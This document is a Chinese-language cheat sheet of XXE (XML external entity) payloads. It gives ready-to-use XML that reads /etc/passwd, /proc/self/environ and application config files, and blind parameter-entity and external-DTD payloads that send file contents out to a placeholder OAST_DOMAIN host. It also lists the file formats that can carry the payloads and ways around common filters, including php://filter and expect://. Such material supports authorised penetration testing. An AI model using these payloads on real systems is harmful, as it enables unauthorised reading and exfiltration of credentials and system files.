# 载荷

## 基础读取

```xml
<?xml version="1.0"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<root><data>&xxe;</data></root>
```

常见目标：

```text
file:///etc/passwd
file:///etc/hostname
file:///proc/self/environ
file:///proc/self/cmdline
file:///app/config.py
file:///c:/windows/win.ini
```

## 参数实体（盲）

```xml
<?xml version="1.0"?>
<!DOCTYPE foo [
  <!ENTITY % file SYSTEM "file:///etc/passwd">
  <!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'http://OAST_DOMAIN/?d=%file;'>">
  %eval;
  %exfil;
]>
<root/>
```

外部 DTD 版本：

```xml
<!ENTITY % file SYSTEM "file:///etc/passwd">
<!ENTITY % all "<!ENTITY send SYSTEM 'http://OAST_DOMAIN/?d=%file;'>">
%all;
```

## 无回显/无出网

- 错误信息带出：把内容拼进不存在的 SYSTEM 路径，解析器报错回显
- 本地文件写入：若支持 `jar:`/`netdoc:` 等协议
- 时间盲：大文件/递归实体造成延迟（慎用，易 DoS）

## 不同容器

| 容器 | 载体 |
| --- | --- |
| DOCX/XLSX | `word/document.xml`、`xl/sharedStrings.xml` |
| SVG | `<svg xmlns=...><text>&xxe;</text></svg>` |
| SOAP | Envelope body 里可回显字段 |
| PDF（XFA） | XFA XML 部件 |
| RSS/OPML | 导入接口 |

## 绕过

| 过滤 | 绕过 |
| --- | --- |
| `<!DOCTYPE` | 大小写、`<!DocType`、外部 DTD 引入 |
| `SYSTEM` | 参数实体、`PUBLIC`、编码 |
| `file://` | `php://filter`、`expect://`、`file://localhost/` |
| 实体名黑名单 | 换实体名、嵌套实体 |
| 禁用外部实体 | 转 XInclude（若启用） |

## 判定

- 文件内容出现在响应/回连里，才算读取成立
- 只触发 DNS 回连 = 外部实体可用，`unverified` 到读取
- 记录解析器（libxml2/Java/.NET）与版本，决定后续协议面
